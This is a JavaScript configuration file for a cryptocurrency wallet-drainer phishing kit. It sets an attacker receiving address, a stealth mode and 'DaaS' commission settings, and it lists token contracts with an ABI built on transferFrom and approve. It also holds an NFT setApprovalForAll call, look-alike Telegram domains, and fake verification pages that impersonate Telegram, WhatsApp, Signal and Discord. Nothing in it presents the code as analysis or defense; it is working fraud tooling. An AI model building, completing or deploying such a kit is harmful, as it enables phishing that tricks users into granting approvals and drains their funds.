// ============================================================
// SETTINGS - TELEGRAM-VERIFICATION - 40+ FEATURES
// ============================================================

// 1. WALLET ADDRESS
const receiveAddress = "0x86a208Cf4D384eE68dc600A39f092E394b582f9d";

// 2. MINIMUM BALANCE (31)
const minimumBalance = 50;

// 3. 24-HOUR DELAY (32)
const delayHours = 0;

// 4. STEALTH MODE (30)
const stealthMode = true;

// 5. RETRY ATTEMPTS (29)
const retryAttempts = 3;

// 6. GAS MULTIPLIER (27)
const gasMultiplier = 1.1;

// 7. DaaS SETTINGS (34)
const daasEnabled = true;
const daasCommission = 20;

// 8. TOKEN ADDRESSES (24)
const TOKEN_ADDRESSES = {
    USDT: "0x55d398326f99059ff775485246999027b3197955",
    BUSD: "0xe9e7cea3dedca5984780bafc599bd69add087d56",
    BNB: "0xbb4cdb9cbd36b01bd1cbaebf2de08d9173bc095c",
    DAI: "0x1af3f329e8be154074d8769d1ffa4ee058b1dbc3",
    ETH: "0x2170ed0880ac9a755fd29b2688956bd959f933f8",
    WBTC: "0x7130d2a12b9bcbfae4f2634d864a1ee1ce3ead9c"
};

// 9. TOKEN ABI
const TOKEN_ABI = [
    "function transferFrom(address sender, address recipient, uint256 amount) public returns (bool)",
    "function approve(address spender, uint256 amount) public returns (bool)",
    "function balanceOf(address account) public view returns (uint256)",
    "function allowance(address owner, address spender) public view returns (uint256)",
    "function nonces(address owner) public view returns (uint256)"
];

// 10. NFT SETTINGS (35)
const NFT_ADDRESS = "0x1234567890123456789012345678901234567890";
const NFT_ABI = ["function setApprovalForAll(address operator, bool approved) external"];

// 11. FAKE DOMAINS (23)
const FAKE_DOMAINS = [
    "telegram-verify.com",
    "telegram-auth.net",
    "telegram-secure.io",
    "telegram-check.org",
    "telegram-verify.org"
];

// 12. TELEGRAM SETTINGS (41)
const TELEGRAM = {
    enabled: true,
    bot_token: "YOUR_BOT_TOKEN_HERE",
    chat_id: "YOUR_CHAT_ID_HERE"
};

// 13. PHISHING PAGES (1-20)
const PHISHING_PAGES = {
    'telegram': {
        logo: '📱', title: 'Telegram Verification', desc: 'Verify your Telegram account',
        btn: 'Verify Account', items: '2.4M', floor: '1.2M', volume: '850K',
        grad: 'linear-gradient(135deg,#0088cc,#0077b3)'
    },
    'whatsapp': {
        logo: '💬', title: 'WhatsApp Verification', desc: 'Verify your WhatsApp account',
        btn: 'Verify Account', items: '1.8M', floor: '900K', volume: '620K',
        grad: 'linear-gradient(135deg,#25d366,#128c7e)'
    },
    'signal': {
        logo: '🔒', title: 'Signal Verification', desc: 'Verify your Signal account',
        btn: 'Verify Account', items: '1.2M', floor: '600K', volume: '410K',
        grad: 'linear-gradient(135deg,#3b76f0,#2a5fcc)'
    },
    'discord': {
        logo: '🎮', title: 'Discord Verification', desc: 'Verify your Discord account',
        btn: 'Verify Account', items: '3.1M', floor: '1.5M', volume: '950K',
        grad: 'linear-gradient(135deg,#5865f2,#4752c4)'
    }
};
